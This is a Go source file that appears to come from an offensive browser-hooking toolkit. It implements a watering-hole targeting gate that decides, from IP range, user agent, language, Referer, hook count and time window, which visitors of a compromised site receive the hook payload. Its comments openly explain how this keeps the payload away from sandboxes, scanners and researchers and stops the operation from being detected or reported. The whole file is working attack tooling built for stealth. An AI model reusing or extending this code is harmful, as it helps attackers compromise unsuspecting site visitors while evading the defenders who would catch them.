package browserhook

// Watering-hole targeting: who gets the payload at all.
//
// THE PROBLEM A WATERING HOLE HAS. A hook planted on a site the target visits is fetched by
// EVERY visitor: the target, their colleagues, the site's other customers, a crawler, a
// URL-scanning mail gateway, a researcher who got the link from someone. Hooking all of
// them is three separate failures at once — the roster fills with noise, the payload (which
// CONTAINS the channel key) lands in a sandbox that keeps it, and the operation gets
// reported by someone who was never in scope.
//
// WHY THIS IS SERVER-SIDE, AND WHY THAT MATTERS. The decision is made HERE, from what the
// request shows, and a non-matching visitor is served an EMPTY script. The alternative —
// shipping the rule inside the payload and letting the page decide — would put the target
// list into every visitor's browser: the first researcher to read the payload would learn
// exactly which network, which browser and which language the operation is after. A
// watering hole's targeting rule is intelligence about the operator's intent, and it does
// not belong on the victim's side of the wire.
//
// WHAT IT CAN AND CANNOT SEE. Only what one HTTP request carries: source address, user
// agent, Accept-Language, Referer, and the time it arrived. That is enough for "this
// office's address space, a corporate Windows browser, arriving from the compromised page"
// and nowhere near enough for "this person". Everything in here is an ADDRESS- AND
// HEADER-level filter; a researcher inside the target's own network still matches, and a
// user agent is a string the client chooses.

import (
	"fmt"
	"net"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Target is the gate. A zero Target matches everything, which is the right default for a
// single-victim XSS and the wrong one for a watering hole — `hook target` says so.
type Target struct {
	// CIDRs limits by source address. The strongest of these filters, because it is the
	// one the client cannot choose — and the weakest in reach, because a NATed office and
	// a VPN pool look identical from here.
	CIDRs []*net.IPNet
	// UA is matched against the user agent. A string the client controls, so treat it as a
	// convenience (keep crawlers out), never as proof of anything.
	UA *regexp.Regexp
	// Langs are Accept-Language prefixes ("de", "en-GB"). Useful to scope a regional
	// campaign; also the header a privacy-hardened browser flattens.
	Langs []string
	// Referer matches where the visitor came from — in a watering hole, the compromised
	// page itself. This is what stops a bare fetch of the hook URL (a scanner following a
	// link out of a proxy log) from arming anything.
	Referer *regexp.Regexp
	// Max stops arming after N distinct hooks. A watering hole that keeps hooking is a
	// watering hole that gets found; this is the blast-radius limit, not a quota.
	Max int
	// Until stops arming at a wall-clock time. An operation has a window; a payload that
	// is still being served after it is an artefact nobody is watching.
	Until time.Time
}

// TargetStats is the funnel. Without it an operator cannot tell "nobody visited" from
// "everybody was filtered out", which are opposite problems with opposite fixes.
type TargetStats struct {
	Served int            `json:"served"`
	Gated  int            `json:"gated"`
	Why    map[string]int `json:"why,omitempty"`
}

type targeting struct {
	mu    sync.Mutex
	t     Target
	set   bool
	stats TargetStats
}

// Match reports whether this request gets the real payload, and if not, which rule refused
// it. The reason is for the OPERATOR's funnel only — the visitor is told nothing.
func (t Target) Match(r *http.Request, hooked int) (bool, string) {
	if !t.Until.IsZero() && time.Now().After(t.Until) {
		return false, "window closed"
	}
	if t.Max > 0 && hooked >= t.Max {
		return false, "max hooks reached"
	}
	if len(t.CIDRs) > 0 {
		ip := net.ParseIP(targetIP(r))
		ok := false
		for _, n := range t.CIDRs {
			if ip != nil && n.Contains(ip) {
				ok = true
				break
			}
		}
		if !ok {
			return false, "source address out of scope"
		}
	}
	if t.UA != nil && !t.UA.MatchString(r.Header.Get("User-Agent")) {
		return false, "user agent did not match"
	}
	if len(t.Langs) > 0 {
		al := strings.ToLower(r.Header.Get("Accept-Language"))
		ok := false
		for _, l := range t.Langs {
			if strings.Contains(al, strings.ToLower(l)) {
				ok = true
				break
			}
		}
		if !ok {
			return false, "language did not match"
		}
	}
	if t.Referer != nil && !t.Referer.MatchString(r.Header.Get("Referer")) {
		// Also catches the empty Referer of a direct fetch, which is what a scanner
		// pulling the URL out of a log looks like.
		return false, "referer did not match"
	}
	return true, ""
}

// targetIP is the address an address FILTER may use. Deliberately not the package's
// clientIP, which annotates a forwarded address with " (via XFF)" for display — that string
// would fail to parse here, and a filter that silently stops matching is worse than one
// that refuses everything.
//
// It prefers the real peer and only then the forwarded header: a watering hole is usually
// fronted by a redirector, but a header the client can set must never be the FIRST thing an
// address filter trusts.
func targetIP(r *http.Request) string {
	if h, _, err := net.SplitHostPort(r.RemoteAddr); err == nil {
		ip := net.ParseIP(h)
		if ip != nil && !ip.IsLoopback() {
			return h
		}
	}
	// Behind a local redirector the peer IS loopback, and then the forwarded header is
	// the only thing there is. Stated plainly in `hook target`: with a redirector in
	// front, address filtering is only as trustworthy as that redirector.
	if xf := r.Header.Get("X-Forwarded-For"); xf != "" {
		return strings.TrimSpace(strings.Split(xf, ",")[0])
	}
	if h, _, err := net.SplitHostPort(r.RemoteAddr); err == nil {
		return h
	}
	return r.RemoteAddr
}

// SetTarget installs the gate. An empty Target clears it.
func (l *Listener) SetTarget(t Target) {
	l.target.mu.Lock()
	defer l.target.mu.Unlock()
	l.target.t = t
	l.target.set = !t.empty()
}

// TargetOf returns the current gate, whether one is set, and the funnel so far.
func (l *Listener) TargetOf() (Target, bool, TargetStats) {
	l.target.mu.Lock()
	defer l.target.mu.Unlock()
	st := l.target.stats
	why := map[string]int{}
	for k, v := range st.Why {
		why[k] = v
	}
	st.Why = why
	return l.target.t, l.target.set, st
}

func (t Target) empty() bool {
	return len(t.CIDRs) == 0 && t.UA == nil && len(t.Langs) == 0 &&
		t.Referer == nil && t.Max == 0 && t.Until.IsZero()
}

// Describe renders the gate for an operator, including the limits of each rule. Printed
// rather than remembered: a filter whose weakness is not in front of you is a filter you
// will over-trust.
func (t Target) Describe() []string {
	var out []string
	for _, n := range t.CIDRs {
		out = append(out, "source address in "+n.String()+
			"  (the client cannot choose this — but a NAT, a VPN pool and a proxy all collapse into one address)")
	}
	if t.UA != nil {
		out = append(out, "user agent matches /"+t.UA.String()+
			"/  (a string the CLIENT chooses: convenience against crawlers, not proof)")
	}
	if len(t.Langs) > 0 {
		out = append(out, "Accept-Language contains one of "+strings.Join(t.Langs, ", ")+
			"  (flattened by privacy-hardened browsers, so this filters THEM out too)")
	}
	if t.Referer != nil {
		out = append(out, "Referer matches /"+t.Referer.String()+
			"/  (ORIGIN ONLY, no path: a hook script is a cross-origin subresource, and the default "+
			"referrer policy sends `https://host/` without the page's path — a rule written against a "+
			"path never matches. A host page with `Referrer-Policy: no-referrer` sends nothing at all, "+
			"which stops the real victim too)")
	}
	if t.Max > 0 {
		out = append(out, fmt.Sprintf("stop arming after %d hook(s)  (blast-radius limit — a watering hole that keeps hooking gets found)", t.Max))
	}
	if !t.Until.IsZero() {
		out = append(out, "stop arming at "+t.Until.Format("15:04:05 MST")+
			"  (the payload is still SERVED after that — as an empty script — so the URL stays alive)")
	}
	return out
}

// ParseTarget builds a gate from operator flags. Errors name the flag, because a mistyped
// CIDR that silently became "match everything" is the worst possible failure here.
func ParseTarget(args []string) (Target, error) {
	var t Target
	for i := 0; i < len(args); i++ {
		a := args[i]
		next := func() (string, error) {
			if i+1 >= len(args) {
				return "", fmt.Errorf("%s needs a value", a)
			}
			i++
			return args[i], nil
		}
		switch a {
		case "--ip", "--cidr":
			v, err := next()
			if err != nil {
				return t, err
			}
			for _, part := range strings.Split(v, ",") {
				part = strings.TrimSpace(part)
				if part == "" {
					continue
				}
				if !strings.Contains(part, "/") {
					// A bare address is a /32/128 — spelled out rather than guessed at.
					if ip := net.ParseIP(part); ip != nil {
						if ip.To4() != nil {
							part += "/32"
						} else {
							part += "/128"
						}
					}
				}
				_, n, err := net.ParseCIDR(part)
				if err != nil {
					return t, fmt.Errorf("--ip %q: %v", part, err)
				}
				t.CIDRs = append(t.CIDRs, n)
			}
		case "--ua":
			v, err := next()
			if err != nil {
				return t, err
			}
			re, err := regexp.Compile(v)
			if err != nil {
				return t, fmt.Errorf("--ua %q: %v", v, err)
			}
			t.UA = re
		case "--lang":
			v, err := next()
			if err != nil {
				return t, err
			}
			for _, p := range strings.Split(v, ",") {
				if p = strings.TrimSpace(p); p != "" {
					t.Langs = append(t.Langs, p)
				}
			}
		case "--referer", "--referrer":
			v, err := next()
			if err != nil {
				return t, err
			}
			re, err := regexp.Compile(v)
			if err != nil {
				return t, fmt.Errorf("--referer %q: %v", v, err)
			}
			t.Referer = re
		case "--max":
			v, err := next()
			if err != nil {
				return t, err
			}
			n, cerr := strconv.Atoi(v)
			if cerr != nil || n < 1 {
				return t, fmt.Errorf("--max %q: want a positive number", v)
			}
			t.Max = n
		case "--for":
			v, err := next()
			if err != nil {
				return t, err
			}
			d, derr := time.ParseDuration(v)
			if derr != nil || d <= 0 {
				return t, fmt.Errorf("--for %q: want a duration like 90m or 4h", v)
			}
			t.Until = time.Now().Add(d)
		case "--clear":
			return Target{}, nil
		default:
			return t, fmt.Errorf("unknown flag %q (have: --ip --ua --lang --referer --max --for --clear)", a)
		}
	}
	return t, nil
}
